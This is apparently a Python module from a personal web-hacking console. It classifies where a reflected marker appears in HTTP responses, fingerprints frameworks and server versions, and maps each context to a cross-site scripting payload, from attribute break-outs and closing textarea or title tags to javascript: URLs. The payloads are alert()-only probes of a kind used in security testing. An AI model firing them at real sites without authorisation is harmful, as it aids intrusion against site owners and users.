# Wanda — personal hacking console
# Created by Saintpeters11 (@saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

"""Response analysis — shared across modules for consistent detection."""

import re
import html as html_mod


def detect_context(body, marker):
    """Find where the marker appears in the response body.

    Returns: dict with keys:
      - found: bool (was marker at all present?)
      - context: str (body / attribute_double / attribute_single /
                     attribute_unquoted / script / comment / href /
                     textarea / tag / json / other / none)
      - escaped: bool (was marker HTML-escaped?)
      - raw: str (first 200 chars around the marker)
    """
    if not body or not marker:
        return {"found": False, "context": "none", "escaped": False, "raw": ""}

    # 1. First try raw — marker appears verbatim
    idx = body.find(marker)
    if idx >= 0:
        start = max(0, idx - 60)
        end = min(len(body), idx + len(marker) + 60)
        snippet = body[start:end]
        context = _classify_context(body, idx)
        return {"found": True, "context": context, "escaped": False, "raw": snippet[:200]}

    # 2. Try HTML-escaped variant
    escaped_variants = [
        html_mod.escape(marker),
        marker.replace("<", "&lt;").replace(">", "&gt;"),
    ]
    for ev in escaped_variants:
        if ev in body:
            idx = body.find(ev)
            start = max(0, idx - 60)
            end = min(len(body), idx + len(ev) + 60)
            return {"found": True, "context": "escaped",
                    "escaped": True, "raw": body[start:end][:200]}

    # 3. Try URL-encoded
    import urllib.parse
    encoded = urllib.parse.quote(marker)
    if encoded != marker and encoded in body:
        idx = body.find(encoded)
        return {"found": True, "context": "url_encoded",
                "escaped": True, "raw": body[max(0,idx-60):idx+len(encoded)+60][:200]}

    return {"found": False, "context": "none", "escaped": False, "raw": ""}


def _classify_context(body, marker_idx):
    """Given the position of the marker in the body — figure out context."""
    before = body[:marker_idx]
    after = body[marker_idx:]

    # Inside <script>...</script>
    if before.rfind("<script") > before.rfind("</script>"):
        return "script"

    # Inside a comment
    if before.rfind("<!--") > before.rfind("-->"):
        return "comment"

    # Inside an attribute — check what quotes surround it
    # find the last opening tag before the marker
    last_open = before.rfind("<")
    last_close = before.rfind(">")
    if last_open > last_close:
        # we're inside a tag — find the last attribute quote
        tag_segment = body[last_open:marker_idx]
        # count double quotes
        if tag_segment.count('"') % 2 == 1:
            return "attribute_double"
        if tag_segment.count("'") % 2 == 1:
            return "attribute_single"
        # check for href/src inside the tag
        if re.search(r'(href|src)\s*=\s*\S*$', tag_segment, re.I):
            return "href"
        return "attribute_unquoted"

    # Inside <textarea>
    if before.rfind("<textarea") > before.rfind("</textarea>"):
        return "textarea"

    # Inside <title>
    if before.rfind("<title") > before.rfind("</title>"):
        return "title"

    # JSON context — only if the whole response looks like JSON (starts with { or [)
    stripped = body.lstrip()
    if stripped.startswith(("{", "[")):
        # body appears to be JSON — do a light sanity check
        try:
            import json as _json
            _json.loads(body)
            return "json"
        except Exception:
            pass

    # otherwise: body of HTML
    return "body"


def detect_framework(headers, body):
    """Detect framework from headers + body. Returns list of (name, source) tuples."""
    body = body or ""
    headers = {k.lower(): v for k, v in (headers or {}).items()}
    found = []

    def _has(s):
        return s in body.lower()

    def _hdr_has(s):
        return any(s in v.lower() for v in headers.values())

    # Laravel
    if _hdr_has("laravel_session") or _has("laravel_session") or "xsrf-token" in str(headers).lower():
        found.append(("Laravel", "cookie/header"))
    # Livewire
    if _has("livewire") or _has("wire:snapshot") or _has("wire:id"):
        found.append(("Livewire", "body"))
    # Django
    if _has("csrfmiddlewaretoken") or _hdr_has("csrftoken"):
        found.append(("Django", "body/cookie"))
    # WordPress
    if _has("wp-content") or _has("wp-includes") or _has("wp-json"):
        found.append(("WordPress", "body"))
    # PHP
    if _hdr_has("php/"):
        found.append(("PHP", "header"))
    # nginx
    if _hdr_has("nginx/"):
        found.append(("nginx", "header"))
    # Apache
    if _hdr_has("apache/"):
        found.append(("Apache", "header"))
    # IIS
    if _hdr_has("microsoft-iis/"):
        found.append(("IIS", "header"))
    # Express
    if _hdr_has("express") or _has("connect.sid"):
        found.append(("Express", "header/cookie"))
    # React
    if _has("data-reactroot") or _has("__react"):
        found.append(("React", "body"))
    # Vue
    if _has("data-v-") or _has("__vue__"):
        found.append(("Vue", "body"))
    # Angular
    if _has("ng-version") or _has("ng-app"):
        found.append(("Angular", "body"))
    # Next.js
    if _has("_next/static"):
        found.append(("Next.js", "body"))
    # Nuxt
    if _has("__nuxt"):
        found.append(("Nuxt.js", "body"))
    # Tailwind
    if _has("tailwind"):
        found.append(("Tailwind", "body"))
    # Alpine.js
    if _has("x-data") or _has("x-on:") or _has("alpine"):
        found.append(("Alpine.js", "body"))
    # jQuery
    if _has("jquery"):
        found.append(("jQuery", "body"))
    # Bootstrap
    if _has("bootstrap"):
        found.append(("Bootstrap", "body"))

    return found


def extract_server_versions(headers):
    """Extract server/php/framework versions from headers."""
    headers = {k.lower(): v for k, v in (headers or {}).items()}
    versions = {}
    for key in ("server", "x-powered-by", "x-aspnet-version", "x-generator"):
        if key in headers:
            versions[key] = headers[key]

    # parse "nginx/1.18.0"
    server = headers.get("server", "")
    m = re.search(r"([A-Za-z][A-Za-z0-9_-]*)/(\d+(?:\.\d+)+)", server)
    if m:
        versions["product"] = m.group(1)
        versions["version"] = m.group(2)

    powered = headers.get("x-powered-by", "")
    m2 = re.search(r"([A-Za-z][A-Za-z0-9_-]*)/(\d+(?:\.\d+)+)", powered)
    if m2:
        versions["powered_product"] = m2.group(1)
        versions["powered_version"] = m2.group(2)

    return versions


def classify_response(status, headers, body):
    """Full response analysis. Returns dict with everything."""
    headers = headers or {}
    body = body or ""

    return {
        "status": status,
        "content_type": (headers.get("Content-Type") or "").split(";")[0],
        "content_length": len(body),
        "is_html": "html" in (headers.get("Content-Type") or "").lower(),
        "is_json": "json" in (headers.get("Content-Type") or "").lower(),
        "is_xml": "xml" in (headers.get("Content-Type") or "").lower(),
        "framework": detect_framework(headers, body),
        "versions": extract_server_versions(headers),
        "empty_body": len(body) == 0,
        "is_error": status is not None and status >= 400,
    }


def suggest_payload_for_context(context, marker):
    """Given a context, return the best payload to try."""
    M = marker
    payloads = {
        "body": f"<script>alert('{M}')</script>",
        "attribute_double": f'"><script>alert("{M}")</script>',
        "attribute_single": f"'><script>alert('{M}')</script>",
        "attribute_unquoted": f" onmouseover=alert('{M}') ",
        "script": f"';alert('{M}')//",
        "comment": f"--><script>alert('{M}')</script>",
        "href": f"javascript:alert('{M}')",
        "textarea": f"</textarea><script>alert('{M}')</script>",
        "title": f"</title><script>alert('{M}')</script>",
        "json": f'"}}<script>alert(\'{M}\')</script>',
    }
    return payloads.get(context, f"<script>alert('{M}')</script>")
